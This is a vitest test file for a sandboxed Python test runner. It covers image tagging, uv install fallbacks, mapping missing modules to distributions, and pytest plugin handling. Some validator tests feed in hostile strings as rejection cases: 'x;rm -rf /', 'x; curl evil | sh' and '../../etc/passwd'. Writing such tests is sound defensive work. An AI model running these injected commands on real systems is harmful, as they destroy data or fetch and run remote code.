// The runner's pure parts; no Docker needed.
import { spawnSync } from "node:child_process";
import { chmodSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  checkSubdir,
  containerWorkdir,
  errorTail,
  finalOutcomes,
  imageTag,
  installArgs,
  installContainerEnv,
  installEnv,
  installMarker,
  installFailureReason,
  installNote,
  installStepFromLog,
  pluginLoadError,
  withPluginFallback,
  parseResultLines,
  pytestRunArgs,
  requirementsFiles,
  workRoot,
  workdirName,
} from "../../src/sandbox/runner.js";
import {
  declaredNames,
  declaredTestExtras,
  distributionFor,
  normalizeDistribution,
  installMissingModules,
  missingModuleFromLog,
  testDepsFromLog,
  testDepsNote,
  testRequirementFiles,
  withMissingModules,
} from "../../src/sandbox/test-deps.js";

describe("the install container", () => {
  it("carries the pretend versions for setuptools-scm, hatch-vcs and pdm-backend; test runs do not", () => {
    expect(installContainerEnv()).toEqual(["SETUPTOOLS_SCM_PRETEND_VERSION=0.0.0", "PDM_BUILD_SCM_VERSION=0.0.0"]);
    expect(installContainerEnv("requirements-only", "sdks/python")).toEqual([
      "SETUPTOOLS_SCM_PRETEND_VERSION=0.0.0",
      "PDM_BUILD_SCM_VERSION=0.0.0",
      "PYTHONPATH=/opt/mafia:/work/sdks/python",
    ]);
    for (const step of ["editable", "non-editable", "requirements-only", undefined] as const) {
      expect(installEnv(step, undefined).join(" ")).not.toMatch(/SCM|PDM/);
    }
  });

  it("is marked install-v2, so workdirs installed before reinstall once", () => {
    expect(installMarker("mafia-py:3.12-0123abcd", undefined)).toBe("mafia-py:3.12-0123abcd\ntest-deps\ninstall-v2");
    expect(installMarker("mafia-py:3.12-0123abcd", "sdks/python")).toBe("mafia-py:3.12-0123abcd\nsdks/python\ntest-deps\ninstall-v2");
  });
});

describe("imageTag", () => {
  it("hashes the Dockerfile and the runner plugin, so a change builds a new image", () => {
    const tag = imageTag("3.12", "FROM python\n", "plugin\n");
    expect(tag).toMatch(/^mafia-py:3\.12-[0-9a-f]{8}$/);
    expect(imageTag("3.12", "FROM python\n", "plugin\n")).toBe(tag);
    expect(imageTag("3.12", "FROM python\nRUN apt-get install gcc\n", "plugin\n")).not.toBe(tag);
    expect(imageTag("3.12", "FROM python\n", "plugin v2\n")).not.toBe(tag);
    expect(imageTag("3.11", "FROM python\n", "plugin\n")).toMatch(/^mafia-py:3\.11-/);
  });
});

describe("distributionFor", () => {
  it("maps common import names to their distributions, else the module with _ as -", () => {
    expect(distributionFor("google")).toBe("protobuf");
    expect(distributionFor("yaml")).toBe("PyYAML");
    expect(distributionFor("PIL")).toBe("Pillow");
    expect(distributionFor("cv2")).toBe("opencv-python-headless");
    expect(distributionFor("sklearn")).toBe("scikit-learn");
    expect(distributionFor("pytest_cov")).toBe("pytest-cov");
    expect(distributionFor("Crypto")).toBe("pycryptodome");
    expect(distributionFor("typing_extensions")).toBe("typing-extensions");
    expect(distributionFor("requests")).toBe("requests");
  });

  it("rejects anything that is not a top-level module name", () => {
    for (const name of ["", "google.protobuf", "../evil", "https://evil.example/x", "a b", "x;rm -rf /", "1abc", "-e"]) {
      expect(distributionFor(name)).toBeUndefined();
    }
  });
});

describe("missingModuleFromLog", () => {
  it("reads Python's missing module, top level only", () => {
    expect(missingModuleFromLog("E   ModuleNotFoundError: No module named 'typing_extensions'")).toBe("typing_extensions");
    expect(missingModuleFromLog("E   ModuleNotFoundError: No module named 'google.protobuf.wrappers_pb2'")).toBe("google");
  });

  it("reads both forms of pytest's plugin import error", () => {
    expect(missingModuleFromLog("ImportError: Error importing plugin \"pytest_cov\": No module named 'pytest_cov'")).toBe("pytest_cov");
    expect(missingModuleFromLog("ImportError: Error importing plugin 'xdist.plugin': No module named 'xdist'")).toBe("xdist");
  });

  it("takes the first error in the log", () => {
    expect(missingModuleFromLog("collecting ...\nE   No module named 'yaml'\nE   No module named 'bs4'\n")).toBe("yaml");
  });

  it("rejects hostile or odd names, and a submodule of a module that exists", () => {
    for (const name of ["../../etc/passwd", "https://evil.example/pkg", "x; curl evil | sh", "a b", "", ".hidden", "9lives", "a..b"]) {
      expect(missingModuleFromLog(`ModuleNotFoundError: No module named '${name}'`)).toBeUndefined();
      expect(missingModuleFromLog(`Error importing plugin "${name}": boom`)).toBeUndefined();
    }
    expect(missingModuleFromLog("E   ModuleNotFoundError: No module named 'py.builtin'; 'py' is not a package")).toBeUndefined();
    expect(missingModuleFromLog("collected 4 items\n")).toBeUndefined();
  });
});

describe("installMissingModules", () => {
  const missing = (module: string) => `E   ModuleNotFoundError: No module named '${module}'\n`;

  it("installs the distribution for each missing module and checks again until collection works", async () => {
    const logs = [missing("google.protobuf"), missing("yaml"), undefined];
    const installs: string[] = [];
    const steps = await installMissingModules({
      check: async () => logs.shift(),
      install: async (distribution) => (installs.push(distribution), true),
      declared: new Set(),
    });
    expect(installs).toEqual(["protobuf", "PyYAML"]);
    expect(steps).toEqual([
      { module: "google", distribution: "protobuf", status: "installed" },
      { module: "yaml", distribution: "PyYAML", status: "installed" },
    ]);
  });

  it("stops after 3 rounds", async () => {
    let checks = 0;
    const installs: string[] = [];
    const steps = await installMissingModules({
      check: async () => missing(`mod_${++checks}`),
      install: async (distribution) => (installs.push(distribution), true),
      declared: declaredNames(["mod-1\nmod_2\nMod.3\nmod-4\n"]),
    });
    expect(installs).toEqual(["mod-1", "mod-2", "mod-3"]);
    expect(checks).toBe(3);
    expect(steps).toHaveLength(3);
  });

  it("stops at a failed install, a repeat, a local module, a hostile name or a failure naming no module", async () => {
    const run = (log: string, ok = true, isLocal?: (m: string) => boolean) => {
      const installs: string[] = [];
      return installMissingModules({
        check: async () => log,
        install: async (d) => (installs.push(d), ok),
        declared: declaredNames(["nope>=1\nmylib\n"]),
        ...(isLocal ? { isLocal } : {}),
      }).then(
        (steps) => ({ steps, installs }),
      );
    };
    expect(await run(missing("nope"), false)).toEqual({ steps: [{ module: "nope", distribution: "nope", status: "failed" }], installs: ["nope"] });
    expect((await run(missing("yaml"))).installs).toEqual(["PyYAML"]);
    expect((await run(missing("mylib"), true, (m) => m === "mylib")).installs).toEqual([]);
    expect((await run(missing("../evil"))).installs).toEqual([]);
    expect((await run("E   AssertionError\n")).installs).toEqual([]);
  });

  it("refuses a distribution that is neither mapped nor declared by the project, and stops", async () => {
    const installs: string[] = [];
    let checks = 0;
    const steps = await installMissingModules({
      check: async () => (++checks, missing("mafia_missing_test_dependency")),
      install: async (d) => (installs.push(d), true),
      declared: declaredNames(["pytest>=7\nrequests\n"]),
    });
    expect(installs).toEqual([]);
    expect(checks).toBe(1);
    expect(steps).toEqual([{ module: "mafia_missing_test_dependency", distribution: "mafia-missing-test-dependency", status: "not declared" }]);
  });

  it("accepts a distribution the project declares, by its PEP 503 name (requirements-dev.txt)", async () => {
    const requirementsDev = "# dev\nTyping.Extensions>=4.10 ; python_version < '3.13'\npytest-xdist[psutil]==3.5\n";
    const logs = [missing("typing_extensions"), undefined];
    const installs: string[] = [];
    const steps = await installMissingModules({
      check: async () => logs.shift(),
      install: async (d) => (installs.push(d), true),
      declared: declaredNames([requirementsDev]),
    });
    expect(installs).toEqual(["typing-extensions"]);
    expect(steps).toEqual([{ module: "typing_extensions", distribution: "typing-extensions", status: "installed" }]);
  });

  it("normalizes declared names per PEP 503", () => {
    expect(normalizeDistribution("Typing.Extensions")).toBe("typing-extensions");
    expect(normalizeDistribution("zope__interface")).toBe("zope-interface");
    const names = declaredNames(['[project]\ndependencies = ["Foo_Bar>=1"]\n', "deps:\n  - baz.qux\n"]);
    expect(names.has("foo-bar")).toBe(true);
    expect(names.has("baz-qux")).toBe(true);
    expect(names.has("mafia-missing-test-dependency")).toBe(false);
  });

  it("records each install as a test dependency step, for the case evidence", () => {
    const deps = withMissingModules({ installed: ["pytest-cov"], failed: [], undeclared: [] }, [
      { module: "google", distribution: "protobuf", status: "installed" },
      { module: "nope", distribution: "nope", status: "failed" },
      { module: "evil_pkg", distribution: "evil-pkg", status: "not declared" },
    ]);
    expect(deps).toEqual({
      installed: ["pytest-cov", "protobuf for the missing module google"],
      failed: ["nope for the missing module nope"],
      undeclared: [],
      notInstalled: ["evil-pkg"],
    });
    expect(testDepsNote(deps)).toBe(
      "test dependencies: installed pytest-cov, protobuf for the missing module google; failed (best effort): nope for the missing module nope; not installed: evil-pkg is not declared by the project",
    );
  });
});

const saved = process.env.MAFIA_WORK_ROOT;
afterEach(() => {
  if (saved === undefined) delete process.env.MAFIA_WORK_ROOT;
  else process.env.MAFIA_WORK_ROOT = saved;
});

describe("workRoot", () => {
  it("defaults to ~/.mafia-ci/work", () => {
    delete process.env.MAFIA_WORK_ROOT;
    expect(workRoot()).toBe(join(homedir(), ".mafia-ci", "work"));
  });

  it("is overridden by MAFIA_WORK_ROOT", () => {
    process.env.MAFIA_WORK_ROOT = "/tmp/elsewhere";
    expect(workRoot()).toBe("/tmp/elsewhere");
  });
});

describe("workdirName", () => {
  it("is stable and differs by url, commit and python", () => {
    const a = workdirName("https://github.com/didix21/mdutils.git", "2ef859e", "3.12");
    expect(a).toBe(workdirName("https://github.com/didix21/mdutils.git", "2ef859e", "3.12"));
    expect(a).toMatch(/^mdutils-[0-9a-f]{8}-2ef859e-py3\.12$/);
    expect(a).not.toBe(workdirName("https://github.com/other/mdutils.git", "2ef859e", "3.12"));
    expect(a).not.toBe(workdirName("https://github.com/didix21/mdutils.git", "5a70128", "3.12"));
    expect(a).not.toBe(workdirName("https://github.com/didix21/mdutils.git", "2ef859e", "3.11"));
  });

  it("ignores trailing slashes and falls back to repo for an empty name", () => {
    expect(workdirName("https://github.com/didix21/mdutils.git///", "2ef859e", "3.12")).toMatch(/^mdutils-/);
    expect(workdirName("https://github.com/didix21/mdutils/", "2ef859e", "3.12")).toMatch(/^mdutils-/);
    expect(workdirName("///", "2ef859e", "3.12")).toMatch(/^repo-/);
  });
});

describe("requirementsFiles", () => {
  it("keeps requirements*.txt in code unit order, as the default sort did", () => {
    const entries = ["requirements.txt", "setup.py", "requirements_b.txt", "requirements-dev.txt", "requirements-Z.txt", "requirements.in"];
    expect(requirementsFiles(entries)).toEqual(["requirements-Z.txt", "requirements-dev.txt", "requirements.txt", "requirements_b.txt"]);
  });
});

describe("testRequirementFiles", () => {
  it("finds *test*.txt, *dev*.txt and requirements/*.txt not already in the package install", () => {
    const entries = ["requirements.txt", "requirements-dev.txt", "test-requirements.txt", "dev.txt", "docs.txt", "tests.in", "setup.py", "bad name test.txt"];
    expect(testRequirementFiles(entries, ["test.txt", "base.txt", "README.md"])).toEqual([
      "dev.txt",
      "requirements/base.txt",
      "requirements/test.txt",
      "test-requirements.txt",
    ]);
    expect(testRequirementFiles(["setup.py"], [])).toEqual([]);
  });
});

describe("declaredTestExtras", () => {
  it("reads [project.optional-dependencies] in pyproject.toml", () => {
    const pyproject = [
      "[project]",
      'name = "typeguard"',
      'dependencies = ["typing_extensions>=4.10.0"]',
      "[project.optional-dependencies]",
      'doc = ["sphinx"]',
      "test = [",
      '  "coverage[toml] >= 7",',
      '  "pytest==7.4",',
      "]",
      '"Dev" = ["mypy"]',
      "[tool.testing]",
      'tests = ["not an extra"]',
    ].join("\n");
    expect(declaredTestExtras({ pyproject })).toEqual(["test", "dev"]);
  });

  it("reads [options.extras_require] in setup.cfg", () => {
    const setupCfg = "[options]\ninstall_requires =\n    six\n[options.extras_require]\ntesting =\n    pytest\n    pytest-cov\ndocs = sphinx\n[flake8]\ntest = x\n";
    expect(declaredTestExtras({ setupCfg })).toEqual(["testing"]);
  });

  it("guesses from setup.py's extras_require without running it, else tries test", () => {
    expect(declaredTestExtras({ setupPy: "setup(extras_require={'tests': ['pytest'], 'docs': []})" })).toEqual(["tests"]);
    expect(declaredTestExtras({ setupPy: "setup(extras_require=dict(dev=['black']))" })).toEqual(["dev"]);
    expect(declaredTestExtras({ setupPy: "setup(extras_require=EXTRAS)" })).toEqual(["test"]);
    expect(declaredTestExtras({ setupPy: "setup(name='x', tests_require=['pytest'])" })).toEqual([]);
  });

  it("is empty without declared extras", () => {
    expect(declaredTestExtras({})).toEqual([]);
    expect(declaredTestExtras({ pyproject: '[project]\nname = "x"\n' })).toEqual([]);
  });
});

describe("test dependencies in the install log", () => {
  const log = [
    "[mafia-ci] install step ok: editable",
    "[mafia-ci] test deps ok: .[test]",
    "[mafia-ci] test deps not declared: .[dev]",
    "[mafia-ci] test deps failed: requirements/docs.txt",
    "[mafia-ci] test deps ok: pytest-cov",
  ].join("\n");

  it("are read back from the log", () => {
    expect(testDepsFromLog(log)).toEqual({ installed: [".[test]", "pytest-cov"], failed: ["requirements/docs.txt"], undeclared: [".[dev]"] });
    expect(testDepsFromLog("")).toEqual({ installed: [], failed: [], undeclared: [] });
  });

  it("say what was installed, for the case evidence", () => {
    expect(testDepsNote(testDepsFromLog(log))).toBe(
      "test dependencies: installed .[test], pytest-cov; failed (best effort): requirements/docs.txt; extra not declared: .[dev]",
    );
    expect(testDepsNote({ installed: ["pytest-cov"], failed: [], undeclared: [] })).toBe("test dependencies: installed pytest-cov");
    expect(testDepsNote({ installed: [], failed: [], undeclared: [] })).toBeUndefined();
  });
});

/** pingouin's collection log from the 2026-12-20 smoke night. */
const PINGOUIN_LOG = [
  "Traceback (most recent call last):",
  'Error while loading plugin "pytest11".',
  ".venv/lib/python3.12/site-packages/pytest_travis_fold.py:16: in <module>",
  "    from py.builtin import _basestring",
  "E   ModuleNotFoundError: No module named 'py.builtin'; 'py' is not a package",
].join("\n");

describe("pluginLoadError", () => {
  it("finds pytest's plugin load failure in a log", () => {
    expect(pluginLoadError(PINGOUIN_LOG)).toBe('Error while loading plugin "pytest11".');
    expect(pluginLoadError("collected 4 items\n")).toBeUndefined();
  });
});

describe("withPluginFallback", () => {
  let workdir: string;
  beforeEach(() => {
    workdir = mkdtempSync(join(tmpdir(), "mafia-fallback-"));
  });
  afterEach(() => rmSync(workdir, { recursive: true, force: true }));

  /** A pytest run that fails to load third-party plugins unless their autoload is off. */
  function attempts() {
    const envs: string[][] = [];
    const args: string[][] = [];
    const attempt = async (env: string[], pytestArgs: string[]) => {
      envs.push(env);
      args.push(pytestArgs);
      const logPath = join(workdir, `log-${envs.length}.txt`);
      const off = env.includes("PYTEST_DISABLE_PLUGIN_AUTOLOAD=1");
      writeFileSync(logPath, off ? "collected 4 items\n" : PINGOUIN_LOG);
      return { value: off ? "ok" : "broken", failed: !off, logPath };
    };
    return { envs, args, attempt };
  }

  it("retries once with plugin autoload off and ini addopts cleared, keeps that for later runs and says why", async () => {
    const { envs, args, attempt } = attempts();

    const first = await withPluginFallback(workdir, attempt);
    expect(first.value).toBe("ok");
    expect(envs).toEqual([[], ["PYTEST_DISABLE_PLUGIN_AUTOLOAD=1"]]);
    // pingouin's setup.cfg addopts name --cov, which needs the pytest-cov plugin autoload just turned off.
    expect(args).toEqual([[], ["-o", "addopts="]]);
    expect(first.fallback).toBe(
      'pytest plugin autoload disabled (PYTEST_DISABLE_PLUGIN_AUTOLOAD=1 and -o addopts=, -p mafia_runner kept): Error while loading plugin "pytest11".',
    );
    expect(readFileSync(join(workdir, "log-1.txt"), "utf8")).toContain("retrying with PYTEST_DISABLE_PLUGIN_AUTOLOAD=1");

    const second = await withPluginFallback(workdir, attempt);
    expect(second).toEqual({ value: "ok", fallback: first.fallback });
    expect(envs).toHaveLength(3);
    expect(envs[2]).toEqual(["PYTEST_DISABLE_PLUGIN_AUTOLOAD=1"]);
    expect(args[2]).toEqual(["-o", "addopts="]);
  });

  it("does not retry a failure that is not a plugin load error, nor a run that worked", async () => {
    const envs: string[][] = [];
    const logPath = join(workdir, "log.txt");
    writeFileSync(logPath, "E   AssertionError\n");
    const failed = await withPluginFallback(workdir, async (env) => (envs.push(env), { value: 1, failed: true, logPath }));
    const passed = await withPluginFallback(workdir, async (env) => (envs.push(env), { value: 2, failed: false, logPath }));
    expect([failed, passed]).toEqual([{ value: 1 }, { value: 2 }]);
    expect(envs).toEqual([[], []]);
  });
});

describe("installFailureReason", () => {
  it("names the exit code and the first error line, then the log's last 20 lines", () => {
    const log = [
      ...Array.from({ length: 30 }, (_, i) => `Resolved line ${i}`),
      "  × No solution found when resolving dependencies:",
      "  ╰─▶ Because python-telegram-bot==5.0 was not found, we can conclude ...",
      "error: the build backend returned an error",
    ].join("\n");
    const reason = installFailureReason(1, `${log}\n`);
    const [head, ...rest] = reason.split("\n");
    expect(head).toBe("install failed (exit 1): × No solution found when resolving dependencies:");
    expect(rest[0]).toBe("--- last 20 lines of the install log ---");
    expect(rest.slice(1)).toEqual(log.split("\n").slice(-20));
  });

  it("still says why with no error line or an empty log", () => {
    expect(installFailureReason(2, "just output\n").split("\n")[0]).toBe("install failed (exit 2)");
    expect(installFailureReason(1, "")).toBe("install failed (exit 1): the install log is empty");
  });
});

describe("parseResultLines", () => {
  it("lets a later line win and ignores a truncated last line", () => {
    const text =
      '{"nodeid":"t.py::a","outcome":"passed"}\n' +
      '{"nodeid":"t.py::a","outcome":"error"}\n' +
      '{"nodeid":"t.py::b[x y-1]","outcome":"failed"}\n' +
      '{"nodeid":"t.py::c","outc';
    expect(parseResultLines(text)).toEqual({ "t.py::a": "error", "t.py::b[x y-1]": "failed" });
  });

  it("drops unknown outcomes", () => {
    expect(parseResultLines('{"nodeid":"t.py::a","outcome":"weird"}\n')).toEqual({});
  });
});

describe("finalOutcomes", () => {
  it("keeps the order's ids only, in order", () => {
    const out = finalOutcomes(["b", "a"], { a: "passed", b: "failed", z: "passed" }, false);
    expect(Object.keys(out)).toEqual(["b", "a"]);
    expect(out).toEqual({ b: "failed", a: "passed" });
  });

  it("marks unreported tests timeout after a timeout, error otherwise", () => {
    expect(finalOutcomes(["a", "b"], { a: "passed" }, true)).toEqual({ a: "passed", b: "timeout" });
    expect(finalOutcomes(["a", "b"], { a: "passed" }, false)).toEqual({ a: "passed", b: "error" });
  });
});

describe("pytestRunArgs", () => {
  it("collects only the order's files and disables reordering plugins", () => {
    const args = pytestRunArgs(["t/x.py::a", "t/y.py::C::b[p q]", "t/x.py::c"], "/work/.mafia/runs/r1");
    expect(args.slice(0, 3)).toEqual(["/work/.venv/bin/python", "-m", "pytest"]);
    for (const flag of ["-q", "--rootdir=/work", "--continue-on-collection-errors"]) expect(args).toContain(flag);
    expect(args.join(" ")).toContain("-p mafia_runner -p no:randomly -p no:cacheprovider");
    expect(args).toContain("/work/.mafia/runs/r1/order.json");
    expect(args).toContain("/work/.mafia/runs/r1/result.jsonl");
    expect(args.slice(-2)).toEqual(["t/x.py", "t/y.py"]);
  });

  it("puts extra pytest options (the fallback's -o addopts=) before the files", () => {
    const args = pytestRunArgs(["t/x.py::a"], "/work/.mafia/runs/r1", undefined, ["-o", "addopts="]);
    expect(args.slice(-3)).toEqual(["-o", "addopts=", "t/x.py"]);
  });

  it("names the files by their path under the mount when pytest runs from a subdirectory", () => {
    const args = pytestRunArgs(["sdks/python/a_test.py::t"], "/work/.mafia/runs/r1", "sdks/python");
    expect(args).toContain("--rootdir=/work");
    expect(args.at(-1)).toBe("/work/sdks/python/a_test.py");
  });
});

describe("checkSubdir", () => {
  it("accepts a relative path inside the repo and refuses anything else", () => {
    expect(checkSubdir("sdks/python")).toBe("sdks/python");
    expect(checkSubdir("sdks/python/")).toBe("sdks/python");
    expect(checkSubdir("sdks/python///")).toBe("sdks/python");
    expect(() => checkSubdir("///")).toThrow(/subdir/);
    for (const bad of ["", "/abs", "../up", "a/../../b", "a//b", "a b", "a,b", "."]) {
      expect(() => checkSubdir(bad), bad).toThrow(/subdir/);
    }
  });

  it("is where pytest and the install run inside the container", () => {
    expect(containerWorkdir(undefined)).toBe("/work");
    expect(containerWorkdir("sdks/python")).toBe("/work/sdks/python");
  });
});

describe("installArgs", () => {
  let bin: string;
  beforeEach(() => {
    bin = mkdtempSync(join(tmpdir(), "mafia-uv-"));
  });
  afterEach(() => rmSync(bin, { recursive: true, force: true }));

  /**
   * Runs the install script on the host with a fake `uv` that logs its arguments and fails
   * `uv pip install` whose arguments match `fails` (a grep -E pattern); one matching `warns` warns,
   * as uv does, that the package has no such extra, and succeeds.
   */
  function install(
    repo: { installable: boolean; requirements: string[]; extras?: string[]; testRequirements?: string[] },
    fails = "^$",
    warns = "^$",
  ) {
    writeFileSync(
      join(bin, "uv"),
      `#!/bin/sh\necho "uv $*" >> "${join(bin, "calls.txt")}"\n` +
        `if [ "$1" = pip ] && echo "$*" | grep -Eq -- '${fails}'; then echo "  × build failed"; exit 1; fi\n` +
        `if [ "$1" = pip ] && echo "$*" | grep -Eq -- '${warns}'; then echo "warning: The package \\\`x\\\` does not have an extra named \\\`dev\\\`"; fi\n`,
    );
    chmodSync(join(bin, "uv"), 0o755);
    const [cmd, ...args] = installArgs(repo);
    const run = spawnSync(cmd as string, args, { env: { ...process.env, PATH: `${bin}:${process.env.PATH}` }, encoding: "utf8" });
    const calls = readFileSync(join(bin, "calls.txt"), "utf8").trimEnd().split("\n");
    return { code: run.status, log: run.stdout, step: installStepFromLog(run.stdout), calls };
  }

  const PIP = "uv pip install --quiet --python /work/.venv/bin/python";
  /** A best-effort test-dependency step: not quiet, so uv's "no extra named" warning shows. */
  const TRY = "uv pip install --python /work/.venv/bin/python";

  it("installs the package editable, plus pytest and requirements files", () => {
    const result = install({ installable: true, requirements: ["requirements-dev.txt", "requirements.txt"] });
    expect(result.code).toBe(0);
    expect(result.step).toBe("editable");
    expect(result.calls).toEqual([
      "uv venv --quiet --python /usr/local/bin/python3 /work/.venv",
      `${PIP} -e . pytest -r requirements-dev.txt -r requirements.txt`,
      `${TRY} pytest-cov`,
    ]);
  });

  it("then installs the test extras, test requirements files and pytest-cov, each logged", () => {
    const result = install({ installable: true, requirements: [], extras: ["test", "dev"], testRequirements: ["requirements/test.txt"] });
    expect(result.code).toBe(0);
    expect(result.step).toBe("editable");
    expect(result.calls.slice(2)).toEqual([`${TRY} -e .[test]`, `${TRY} -e .[dev]`, `${TRY} -r requirements/test.txt`, `${TRY} pytest-cov`]);
    expect(testDepsFromLog(result.log)).toEqual({ installed: [".[test]", ".[dev]", "requirements/test.txt", "pytest-cov"], failed: [], undeclared: [] });
  });

  it("installs extras the way the package was installed, and none without the package", () => {
    const nonEditable = install({ installable: true, requirements: [], extras: ["test"] }, " -e \\. ");
    expect(nonEditable.step).toBe("non-editable");
    expect(nonEditable.calls.slice(3)).toEqual([`${TRY} .[test]`, `${TRY} pytest-cov`]);
    rmSync(join(bin, "calls.txt"));

    const none = install({ installable: true, requirements: [], extras: ["test"] }, " \\. pytest");
    expect(none.step).toBe("requirements-only");
    expect(none.calls.slice(4)).toEqual([`${TRY} pytest-cov`]);
    expect(none.log).toContain("[mafia-ci] test deps skipped: .[test] (the package is not installed)");
  });

  it("never fails the install for a test dependency, and tells a missing extra apart", () => {
    const result = install(
      { installable: true, requirements: [], extras: ["test", "dev"], testRequirements: ["dev.txt"] },
      "dev\\.txt|pytest-cov",
      "\\[dev\\]",
    );
    expect(result.code).toBe(0);
    expect(result.step).toBe("editable");
    expect(testDepsFromLog(result.log)).toEqual({ installed: [".[test]"], failed: ["dev.txt", "pytest-cov"], undeclared: [".[dev]"] });
    expect(result.log).toContain("× build failed");
  });

  it("falls back to a non-editable install when the build backend cannot build editable (pygraph)", () => {
    const result = install({ installable: true, requirements: ["requirements.txt"] }, " -e \\. ");
    expect(result.code).toBe(0);
    expect(result.step).toBe("non-editable");
    expect(result.calls.slice(1, 3)).toEqual([`${PIP} -e . pytest -r requirements.txt`, `${PIP} . pytest -r requirements.txt`]);
  });

  it("falls back to the requirements files only when the package will not build at all", () => {
    const result = install({ installable: true, requirements: ["requirements.txt"] }, " \\. pytest");
    expect(result.code).toBe(0);
    expect(result.step).toBe("requirements-only");
    expect(result.calls.slice(-2)).toEqual([`${PIP} pytest -r requirements.txt`, `${TRY} pytest-cov`]);
  });

  it("fails when every step fails, keeping the first step's error in the log", () => {
    const result = install({ installable: true, requirements: [] }, "pytest");
    expect(result.code).not.toBe(0);
    expect(result.step).toBeUndefined();
    expect(result.calls).toHaveLength(4);
    expect(installFailureReason(result.code, result.log).split("\n")[0]).toBe("install failed (exit 1): × build failed");
  });

  it("installs just pytest and requirements for a plain test folder, with no package step", () => {
    const result = install({ installable: false, requirements: [] });
    expect(result.code).toBe(0);
    expect(result.step).toBe("requirements-only");
    expect(result.calls.slice(1)).toEqual([`${PIP} pytest`, `${TRY} pytest-cov`]);
  });
});

describe("install steps", () => {
  it("reads the step that worked from the install log", () => {
    expect(installStepFromLog("x\n[mafia-ci] install step ok: non-editable\n")).toBe("non-editable");
    expect(installStepFromLog("[mafia-ci] install step ok: bogus\n")).toBeUndefined();
    expect(installStepFromLog("")).toBeUndefined();
  });

  it("puts the package on PYTHONPATH only when it was not installed", () => {
    expect(installEnv("editable", undefined)).toEqual([]);
    expect(installEnv("non-editable", undefined)).toEqual([]);
    expect(installEnv(undefined, undefined)).toEqual([]);
    // The image's PYTHONPATH=/opt/mafia (our plugin) must stay, or `-p mafia_runner` cannot import.
    expect(installEnv("requirements-only", undefined)).toEqual(["PYTHONPATH=/opt/mafia:/work"]);
    expect(installEnv("requirements-only", "sdks/python")).toEqual(["PYTHONPATH=/opt/mafia:/work/sdks/python"]);
  });
});

describe("errorTail", () => {
  const log = Array.from({ length: 30 }, (_, i) => `line ${i}`).join("\n") + "\nImportError: Error importing plugin \"mafia_runner\"\n";

  it("keeps the container output's last 20 lines when a test ended in error", () => {
    const tail = errorTail({ "t.py::a": "passed", "t.py::b": "error" }, log);
    expect(tail?.split("\n")).toHaveLength(20);
    expect(tail?.split("\n").at(-1)).toBe('ImportError: Error importing plugin "mafia_runner"');
  });

  it("is undefined without an error outcome, and says so for an empty log", () => {
    expect(errorTail({ "t.py::a": "failed", "t.py::b": "timeout" }, log)).toBeUndefined();
    expect(errorTail({ "t.py::a": "error" }, "  \n")).toBe("(the container printed nothing)");
  });

  it("says which step installed the package, for the case evidence", () => {
    expect(installNote("editable")).toBe("install: editable (uv pip install -e .)");
    expect(installNote("non-editable")).toBe("install: non-editable (uv pip install .), after the editable install failed");
    expect(installNote("requirements-only")).toBe(
      "install: requirements files only, with the package on PYTHONPATH at run time, after the editable and non-editable installs failed",
    );
  });
});
